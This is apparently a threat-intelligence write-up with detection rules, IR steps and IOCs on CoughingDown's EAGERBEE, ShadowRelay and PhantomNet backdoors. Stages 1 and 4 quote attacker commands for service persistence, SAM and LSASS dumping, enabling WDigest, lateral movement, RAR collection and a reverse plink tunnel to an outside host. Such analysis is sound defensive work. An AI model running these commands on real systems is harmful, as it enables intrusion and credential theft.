---
date: 2026-12-04
title: "CoughingDown's implant stack in Russia and Belarus: EAGERBEE HiveMind, ShadowRelay and a WebAssembly-loaded PhantomNet"
clusters: ["CoughingDown"]
cluster_country: "Chinese-speaking (China nexus)"
techniques_enterprise: [T1543.003, T1569.002, T1620, T1055.001, T1027.002, T1036.003, T1036.004, T1574.001, T1059.003, T1059.010, T1053.005, T1047, T1021.001, T1112, T1003.001, T1003.002, T1087.002, T1018, T1049, T1560.001, T1572, T1090.001, T1071.001, T1573.001, T1095, T1070.006, T1562.001]
techniques_ics: []
platforms: [windows]
sectors: [government, education, research, enterprise]
category: espionage
---

# CoughingDown's implant stack in Russia and Belarus: EAGERBEE HiveMind, ShadowRelay and a WebAssembly-loaded PhantomNet

## TL;DR
On 2026-12-03 Kaspersky researchers Anton Kargin and Konstantin Isakov linked three backdoors, EAGERBEE, ShadowRelay and a new PhantomNet, to each other and to the HelloNet campaign that abused the ViPNet update system, and tied the use of the three implants to the Chinese-speaking group CoughingDown. EAGERBEE and ShadowRelay hit dozens of government, education, science and business organizations in Russia and Belarus; the new PhantomNet was seen in fewer than ten Russian government, science and education organizations. EAGERBEE has been used against Russian targets since at least April 2022, so dwell time can be measured in years on some networks, although no per-victim figure is published. It matters today because the report gives hunters new material: the HiveMind plugin, a WebAssembly loader, Typhoon Loader, service names, command lines, C2 addresses and MD5 hashes.

## Attribution and confidence
- **Cluster:** CoughingDown (Kaspersky name; the vendor noted similarities to Higaisa and Ghost Dragon in 2020). Confidence for this repository: **medium**.
- **Vendor and date:** Kaspersky Securelist, 2026-12-03. The authors link the use of the three implants to CoughingDown and state that this overlap covers only some HelloNet episodes and cannot be extended to the whole campaign.
- **Shared tooling:** PhantomNet (also SManager, DOWNTOWN, Core Module) has been used by several Chinese-speaking groups since 2017, and EAGERBEE (also Donnect, Thumtais, HDMan) by CoughingDown, Worok and Obstinate Mogwai. A family match alone does not identify the operator.
- **ShadowRelay:** the researchers could not definitively link the implant to any known group.

| Overlap | Evidence in the report | Weight |
|---|---|---|
| EAGERBEE and CoughingDown | Services created the same day with the same web shell; a shared C2 server (Kaspersky, January 2025) | Medium |
| ShadowRelay and EAGERBEE | A ShadowRelay session installed `zomnet.dll` as a service in May 2026 | High (observed action) |
| ShadowRelay and HelloNet | C2 5.39.253[.]206 had been used earlier for a HelloNet reverse SSH tunnel | Medium |
| PhantomNet and HelloNet | HelloBackdoor launched PhantomNet; PhantomNet RemoteShell later launched ShadowRelay | High (observed action) |
| IronHusky, Worok, Obstinate Mogwai | Other vendors attribute parts of this tooling differently | Open |

**Genealogy in this repository:** no network indicator from this case appears in the aggregated feed of earlier cases. Related by theme only: the [UAT-8302 case](../../05/2026-05-11_UAT-8302-China-Government-Espionage/) (government espionage).

## Kill chain — summary table
| Stage | MITRE | Detail |
|---|---|---|
| 1. EAGERBEE service persistence | T1543.003, T1036.004, T1027.002 | DLLs in System32 loaded by `svchost.exe -k netsvcs`; initial access unknown |
| 2. HiveMind in memory | T1620, T1055.001 | Plugin fetched over TLS, XOR plus zlib, reflectively loaded; about 49 main commands |
| 3. ShadowRelay beside it | T1569.002, T1095, T1090.001 | Modular relay implant, loader service `AppMgmt`, AES over TCP 443 |
| 4. Hands-on-keyboard | T1572, T1047, T1053.005, T1003.002, T1560.001 | Recon, renamed plink tunnels, WMI and task lateral movement, credential dumping, RAR theft |
| 5. HelloNet foothold on ViPNet hosts | T1574.001, T1562.001 | HelloInjector and HelloBackdoor in ViPNet folders; `puh.exe` adds Application Control exclusions |
| 6. PhantomNet 2026 | T1059.010, T1620, T1071.001, T1573.001 | AutoIt first run, then WasmLoader and service `ScNetSvc`; AES over WebSocket |
| 7. Reinforcement | T1620, T1095, T1059.003 | Typhoon Loader fetches shellcode; ShadowRelay reinstalled through PhantomNet RemoteShell |

The stages are a component view assembled from several hosts, not one linear intrusion.

![CoughingDown implant stack kill chain](./kill_chain.svg)

The left lane follows the implants as they appear on victim hosts; the right lane pairs each step with its infrastructure or detection anchor. Red badges mark the strongest anchors: the service DLL registration, the renamed plink tunnel and the files dropped in the Public Libraries folder.

## Stage-by-stage detail

### Stage 1 — EAGERBEE as a svchost service
The initial infection vector is unknown. Kaspersky found several dozen infected hosts:

```text
C:\Windows\System32\zomnet.dll    service Ntmssvc   C:\Windows\System32\svchost.exe -k netsvcs
C:\Windows\System32\imsman.dll    service Irmon
C:\Windows\System32\ntmsvers.dll  listed as an EAGERBEE sample, no service name published
```
`imsman.dll` (internal name `zmm_tls_dll_v3.dll`, compiled 2023-05-08, on hosts since November 2025) is protected with VMProtect and uses `top.argshipgis[.]com`. The install commands captured in May 2026:

```text
sc create Ntmssvc binpath= "C:\Windows\System32\svchost.exe -k netsvcs" type= share start= auto displayname= "Network Monitor Serial Service"
sc description Ntmssvc "Retrieves the serial number of any portable music player connected to your computer."
sc failure Ntmssvc reset= 0 actions= restart/0
reg add HKLM\SYSTEM\CurrentControlSet\Services\Ntmssvc\Parameters /v ServiceDll /t REG_EXPAND_SZ /d C:\Windows\System32\zomnet.dll
reg add HKLM\SYSTEM\CurrentControlSet\Services\Ntmssvc\Parameters /v ServiceMain /t REG_SZ /d ServiceMain
reg add HKLM\SYSTEM\CurrentControlSet\Services\Ntmssvc\Parameters /v ServiceDllUnloadOnStop /t REG_DWORD /d 1
```
MITRE: T1543.003 Windows Service; T1036.004 Masquerade Task or Service; T1027.002 Software Packing.

### Stage 2 — HiveMind, the memory-only plugin
HiveMind (`puredllHM2x64.dll`, exports `b` and `Transfile`) was found inside `svchost.exe -k netsvcs -s Irmon`. The server sends it over TLS with a second layer, then zlib:

```python
def transform_bytes(data):
    return bytes(((b ^ 0xB2) - (i % 100)) & 0xFF for i, b in enumerate(data))
```
It is loaded with the open-source MemoryModule project and initialised by calling `Transfile` with length -2. It has 49 main commands (52 with auxiliary ones): lateral movement through WMI, Task Scheduler, legacy AT and a one-time RPC-created service; certificate store collection; SOCKS proxy; a hidden `cmd.exe` with the `explorer.exe` token; slow exfiltration that reads raw disk clusters into `%TEMP%\~raXXXX.tmp` when access is denied. In use against Russian organizations since at least July 2024.

MITRE: T1620 Reflective Code Loading; T1055.001 DLL Injection; T1070.006 Timestomp.

### Stage 3 — ShadowRelay
Deployed in about a third of EAGERBEE cases. Its loader runs as service `AppMgmt` and restarts the implant when `CryptoAxw.exe` is not running:

```text
C:\ProgramData\Taxcom\CryptoAxw.exe 078735a8a5c0543205e4
```
Published configuration: client mode, 5.39.253[.]206:443, AES, reconnect value 456, beacon timeout 58, service name `svcsvc` described as "OneDrive client application". It supports client and server modes, injection, port reuse and relaying for nodes without internet access. Two in-memory plugins export `plugin_init`, `plugin_deinit` and `plugin_task`: a three-channel shell (`##RRSET` stops it) and a file plugin that packs directories into `C:\Windows\Temp\<10 random>.tar` and runs files through a self-deleting `.bat`.

MITRE: T1569.002 Service Execution; T1095 Non-Application Layer Protocol; T1090.001 Internal Proxy; T1059.003 Windows Command Shell.

### Stage 4 — Post-exploitation through ShadowRelay
```text
net use | net user <username> /do | net group <group> /do | tasklist
ping -w 1 -n 1 <ip> | findstr "TTL="
netstat -ano >>$temp\tmp.ini
psping.exe -accepteula <ip>
iplircmd.exe /I <node id>                      (legitimate ViPNet tool)
<renamed plink> -C -N -R 8291:<local_ip>:8291 <user>@107.148.37[.]48 -P 58311 -pw <password>
schtasks /Create /S <ip> ... /SC ONCE /ST 19:00 /TN docker /TR <cmd> /RU system
wmic /node:<ip> ... process call create <cmd>
wmic RDTOGGLE WHERE ServerName=<domain> call SetAllowTSConnections 1
reg add HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest /v UseLogonCredential /t REG_DWORD /d 1 /f
reg save hklm\sam sabg.log
proc.exe -ma 1140 -accepteula c:\windows\tasks\1.dmp      (renamed ProcDump)
rar.exe a -r -inul -m5 -hp<password> ...tmp.dat z:\<software>*.doc *.xls *.vsd* *.pdf
```
Plink names seen: `anythink.exe`, `mozproxy.exe`, `frontpage.exe`, `psagent.exe`, `chromeupdate.exe`, `pagent.exe`. One theft attempt targeted documentation for specialised Russian software.

MITRE: T1572 Protocol Tunneling; T1036.003 Rename Legitimate Utilities; T1047 WMI; T1053.005 Scheduled Task; T1021.001 RDP; T1112 Modify Registry; T1003.001 LSASS Memory; T1003.002 SAM; T1087.002, T1018, T1049 discovery; T1560.001 Archive via Utility.

### Stage 5 — HelloNet components and ViPNet tampering
```text
C:\Program Files (x86)\InfoTeCS\VIPNet Update System\wtsapi32.dll   HelloInjector
C:\Program Files (x86)\InfoTeCS\ViPNet CSP\Rngsdkcfg.Exe            HelloBackdoor
C:\Windows\puh.exe        Usage: %s [add|del] path [white|black]
```
The July 2026 HelloNet report describes the implants being launched through the ViPNet update system, with `wtsapi32.dll` sideloaded by an update-service binary. In the new report, HelloBackdoor ran all later actions, and `puh.exe` used undocumented COM calls to add `autoit3.exe` to ViPNet Application Control exclusions.

MITRE: T1574.001 DLL hijacking; T1562.001 Disable or Modify Tools.

### Stage 6 — PhantomNet 2026 and WasmLoader
On first run, AutoIt executes `auto.au3`, which decrypts `data.dat` (AES-256-CBC; the key is the SHA-256 of the file's last 16 bytes). Persistence then moves to WasmLoader (`mscoree.dll`), which runs WebAssembly bytecode with Wasm3 and exposes five native functions (`alloc_exec_memory`, `write_shellcode`, `execute_shellcode`, `set_shellcode`, `decrypt_aes256`).

```text
%PUBLIC%\Libraries\  data.dat  mscoree.dll  clrver.exe  mscoree.cab  *.ext  auto.au3  AutoIt3.exe  cf_%08x.dat  cache.dat
C:\ProgramData\path          loader path, each byte stored as ~(byte ^ 0x4B)
C:\ProgramData\SysConfig.dat persistence settings, XOR key 7A 3F 92 5E C1 4F D5 2B
service ScNetSvc, display name "Network Services Manager", svchost.exe -k netsvcs
C2 45.89.229[.]19:80, WebSocket with AES-256-CBC on top
```
New modes, not yet seen in the wild: **Cascade** (relay for hosts that cannot reach the C2) and **HideNet** (injection into `cmd.exe` and `powershell.exe`). Two plugins were seen in use: ExplorerManager (files, 50 KB upload chunks on up to three threads, one-time `TempExec_*` tasks) and RemoteShell (22 built-in commands and a dropped `winpty-agent.exe`).

MITRE: T1059.010 AutoIt; T1620; T1543.003; T1071.001 Web Protocols; T1573.001 Symmetric Cryptography; T1053.005.

### Stage 7 — Typhoon Loader and ShadowRelay again
In mid-June 2026 the operators deployed `C:\Windows\System32\tsvipsrv.dll` (Typhoon Loader): VMProtect, reflective self-load through the `EnumSystemGeoID` callback, configuration in `C:\Windows\Fonts\HOTTOWER.TTF`, a custom binary protocol over raw TCP to 176.32.39[.]195 using direct AFD calls. In early July they installed ShadowRelay and two days later started it with PhantomNet:

```text
wmic process call create "cmd /c c:\progra~1\sobol\SblUpdate64.exe 0087aefedb61f3a53b2c"
```
An unidentified binary was also run: `C:\Windows\cursors\vmtools.exe --dat_file ig.tp --dat_key "..."`.

MITRE: T1620; T1095; T1047.

## RE notes
| Component | SHA256 | Lang | Packer | Notes |
|---|---|---|---|---|
| EAGERBEE `imsman.dll` | not published (MD5 CED9A1D9F49704D4FBC9A3B03D8610A1) | native x64 | VMProtect | WinAPI and control-flow obfuscation, exports ServiceMain |
| HiveMind `puredllHM2x64.dll` | not published | native x64 | none | Memory only; built 2022-04-26 |
| ShadowRelay | not published | native | VMProtect on the July sample | JSON configuration, in-memory plugins |
| WasmLoader `mscoree.dll` | not published | C | not stated | Wasm3 runtime |
| Typhoon Loader `tsvipsrv.dll` | not published (MD5 6A63D036581E091260E959F2821A7BAF) | native | VMProtect | Modified djb2 API hashing, AFD sockets |

- **Anti-analysis:** VMProtect on selected components; Typhoon Loader avoids `ws2_32` and calls `NtDeviceIoControlFile` with AFD IOCTLs, so user-mode hooks on socket APIs do not see its traffic.
- **Developer traces:** build paths contain `SManger2025` and `Code2025_LZ_2`, so the developers still call the family SManager or LZ RAT.
- **Plugin ABI change:** the exports used since 2017 became `RetrievePluginDetails`, `ObtainPluginCode`, `CreatePluginInstance` and `DestroyPluginInstance`. Rules keyed on the old names miss the new plugins.
- This repository did not obtain or analyse samples; all RE content comes from the vendor report.

## Detection strategy

### Telemetry that matters
- Sysmon EID 13 (service `ServiceDll` writes), EID 1 (process creation), EID 11 (file creation), EID 7 (image load into `svchost.exe`), EID 3 and 22 (network and DNS).
- Windows System EID 7045 and Security EID 4697 (service install), 4698 (scheduled task).
- Defender XDR `DeviceRegistryEvents`, `DeviceProcessEvents`, `DeviceFileEvents`, `DeviceImageLoadEvents`, `DeviceNetworkEvents`.
- Perimeter flow, DNS and proxy logs; ViPNet Application Control configuration.

### Detection coverage
| Engine | File | Logic |
|---|---|---|
| Sigma | [01](./sigma/01_eagerbee_service_dll_registry_known_paths.yml) | `ServiceDll` pointing to published DLLs, or the `ScNetSvc` key |
| Sigma | [02](./sigma/02_service_install_commands_ntmssvc_netsvcs.yml) | `sc` and `reg` install commands with the fake service text |
| Sigma | [03](./sigma/03_renamed_plink_reverse_tunnel.yml) | Renamed plink reverse tunnel (names, server IPs, flag heuristic) |
| Sigma | [04](./sigma/04_phantomnet_public_libraries_file_drop.yml) | Files at published PhantomNet and HelloNet paths |
| KQL | [k1](./kql/k1_services_dll_persistence_eagerbee_phantomnet.kql) | Service persistence correlation per device |
| KQL | [k2](./kql/k2_post_exploitation_command_cluster.kql) | Three or more operator behaviours in one hour |
| KQL | [k3](./kql/k3_hash_network_file_indicator_sweep.kql) | MD5, IP, domain and path sweep |
| YARA | [rules](./yara/eagerbee_shadowrelay_phantomnet_2026_strings.yar) | Published strings for loader, plugins and implants (3 rules) |
| Suricata | [rules](./suricata/coughingdown_2026_c2_indicators.rules) | C2 domains and IPs (6 sids) |

No rule was run against real telemetry or samples. The YARA and Suricata files were not compiled with their engines.

### Threat hunting hypotheses
- **H1:** service DLL persistence under `netsvcs`. [hunt](./hunts/peak_h1_service_dll_persistence.md)
- **H2:** renamed plink tunnels and lateral movement. [hunt](./hunts/peak_h2_renamed_plink_and_lateral_movement.md)
- **H3:** PhantomNet footprint on ViPNet hosts. [hunt](./hunts/peak_h3_phantomnet_footprint_vipnet_hosts.md)

## Incident response playbook

### First 60 minutes (triage)
1. Sweep for the three EAGERBEE DLL names, `ScNetSvc` and the `Network Monitor Serial Service` display name.
2. Block and search the published IPs and domains at the perimeter; export all matching flows with source hosts.
3. Capture memory on every hit before touching services: HiveMind, ShadowRelay plugins and PhantomNet live in memory.
4. Identify ViPNet hosts and compare Application Control exclusions with a known-good export.
5. Find outbound SSH from servers that should never originate it, including non-standard ports such as 58311.
6. Treat WDigest `UseLogonCredential = 1` as an active credential-theft signal.

### Artifacts to collect
| Artifact | Path | Tool | Why |
|---|---|---|---|
| Memory image | host RAM | WinPmem, Magnet RAM Capture | Memory-only plugins and decrypted configs |
| Service keys | `HKLM\SYSTEM\CurrentControlSet\Services` | `reg export`, RECmd | `ServiceDll` persistence |
| Event logs | `C:\Windows\System32\winevt\Logs` | EvtxECmd | 7045, 4697, 4698, process creation |
| PhantomNet set | `%PUBLIC%\Libraries`, `C:\ProgramData\path`, `C:\ProgramData\SysConfig.dat` | file copy | Payload, loader, configuration |
| Loader config | `C:\Windows\Fonts\HOTTOWER.TTF` | file copy | Typhoon Loader C2 and port |
| ViPNet folders and policy | `C:\Program Files (x86)\InfoTeCS` | file copy, vendor export | Sideloaded DLLs and exclusions |
| Execution history | Prefetch, Amcache, SRUM | EZ Tools | plink, rar and ProcDump execution |

### IR queries and commands
```powershell
# Author: Jarmi
Get-ChildItem HKLM:\SYSTEM\CurrentControlSet\Services | ForEach-Object {
  $d = (Get-ItemProperty "$($_.PSPath)\Parameters" -ErrorAction SilentlyContinue).ServiceDll
  if ($d -match 'zomnet|imsman|ntmsvers' -or $_.PSChildName -eq 'ScNetSvc') { "$($_.PSChildName) -> $d" }
}
Get-ChildItem "$env:PUBLIC\Libraries" -Force | Where-Object Extension -ne '.library-ms'
Get-ItemProperty HKLM:\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest
```
```kql
// Author: Jarmi
DeviceNetworkEvents
| where Timestamp > ago(30d)
| where RemoteIP in ("5.39.253.206","38.180.38.218","107.148.37.48","82.25.35.104","45.89.229.19","176.32.39.195")
| project Timestamp, DeviceName, InitiatingProcessFileName, InitiatingProcessCommandLine, RemoteIP, RemotePort
```

### Containment, eradication, recovery
- Isolate affected hosts together; these implants can relay for each other, so cleaning one at a time leaves a path back.
- Remove services, DLLs, loaders and Public Libraries files only after imaging; check each host for all three families, not just the one that alerted.
- Reset local, domain and service credentials; assume LSASS and SAM contents were taken where dumping is seen, and disable WDigest caching.
- Exit criteria: no published services, files or exclusions on any host, no traffic to published infrastructure for 30 days, ViPNet components verified.
- **Do not** rely on IP and domain blocking alone, reboot before memory capture, or close the case after removing only EAGERBEE.

### Recovery validation
- Re-run H1 to H3 weekly for at least 90 days.
- Rebuild a baseline of `netsvcs` services and ViPNet exclusions and alert on drift.
- Confirm that no server originates SSH to the internet.

## IOCs
| Type | Value | Context | Confidence | Source |
|---|---|---|---|---|
| ipv4 | 5.39.253.206 | ShadowRelay C2 and plink SSH server | medium | Securelist 2026-12-03 |
| ipv4 | 38.180.38.218 | ShadowRelay C2 | medium | Securelist |
| ipv4 | 107.148.37.48 | Plink SSH server, port 58311 | medium | Securelist |
| ipv4 | 82.25.35.104 | EAGERBEE C2 | medium | Securelist |
| ipv4 | 45.89.229.19 | PhantomNet C2, port 80 | medium | Securelist |
| ipv4 | 176.32.39.195 | Typhoon Loader C2 | medium | Securelist |
| domain | top.argshipgis[.]com | EAGERBEE C2 | medium | Securelist |
| domain | top.glongtim[.]com | EAGERBEE C2 | medium | Securelist |
| domain | seat.glongtim[.]com | EAGERBEE C2 | medium | Securelist |
| md5 | D7078D00009D85CC42AA367635D4DDC4 | EAGERBEE `zomnet.dll` | high | Securelist |
| md5 | CED9A1D9F49704D4FBC9A3B03D8610A1 | EAGERBEE `imsman.dll` | high | Securelist |
| md5 | 9466AA6A33EE07D0B3CB4189D439A3CA | ShadowRelay | high | Securelist |
| md5 | 6A63D036581E091260E959F2821A7BAF | Typhoon Loader | high | Securelist |
| md5 | 49D010BCE681DF8D560184E5AAA3CFE2 | WasmLoader | high | Securelist |
| path | C:\ProgramData\Taxcom\CryptoAxw.exe | ShadowRelay launch path | high | Securelist |

The full list (16 MD5 hashes, network indicators, paths and strings) is in [iocs.csv](./iocs.csv). Only MD5 hashes are published. This case has no CVE, so there is no KEV cross-reference and no `kev.md`.

## Secondary findings
- **Eight malicious PyPI packages use a developer's own dependencies as the decryption key** (Island research): payload split across two packages, persistence through a `.pth` file, campaign active since 2026-09-25. ([The Hacker News](https://thehackernews.com/2026/12/8-malicious-pypi-packages-use-python.html))
- **A critical TeamCity On-Premises flaw lets unauthenticated clients impersonate build agents**; fixed in 2026.1.7, 2026.2.3 and 2026.3. JetBrains reports no exploitation, watchTowr says it already sees attempts. Restrict `/app/agents`. ([The Hacker News](https://thehackernews.com/2026/12/critical-jetbrains-teamcity-flaw-lets.html))
- **Acronis backup plugin for cPanel and WHM is being exploited** in limited attacks and was added to the CISA KEV catalog on 2026-12-03, as reported; check protection plans for unknown pre and post commands. ([The Hacker News](https://thehackernews.com/2026/12/hackers-target-acronis-backup-plugin.html))

## Pedagogical anchors
- A service is only as trustworthy as its `ServiceDll`: familiar service names under `svchost.exe` hide foreign code.
- Renaming plink changes neither its command-line grammar nor its version resources.
- Local security products have allow lists, and attackers edit them instead of killing the product.
- Several implants on one victim is redundancy by design: scope for all of them before eradicating any.
- Keep attribution as narrow as the evidence: the vendor links three implants to a group, not the whole campaign.

## What's in this folder
| File | Purpose |
|---|---|
| [README.md](./README.md) | This analysis. |
| [kill_chain.svg](./kill_chain.svg) | Two-lane kill chain diagram. |
| [iocs.csv](./iocs.csv) | Indicators with context and confidence. |
| [sigma/](./sigma/) | Four Sigma rules. |
| [kql/](./kql/) | Three KQL queries. |
| [yara/](./yara/) | Three YARA rules in one file. |
| [suricata/](./suricata/) | Six Suricata signatures. |
| [hunts/](./hunts/) | Three PEAK hunts. |

## Sources
- [Securelist: From EAGERBEE to PhantomNet 2026](https://securelist.com/eagerbee-phantomnet-2026-backdoors-hellonet/122145/)
- [Securelist: HelloNet campaign via the ViPNet update system (July 2026)](https://securelist.com/hellonet-vipnet/120700/)
- [Security Online: PhantomNet backdoor 2026 links to EAGERBEE and HelloNet](https://securityonline.info/phantomnet-backdoor-2026-eagerbee-hellonet/)
- [Cybersecurity News: Chinese-speaking hackers spy on government networks](https://cybersecuritynews.com/chinese-speaking-hackers/)
- [The Hacker News: malicious PyPI packages](https://thehackernews.com/2026/12/8-malicious-pypi-packages-use-python.html)
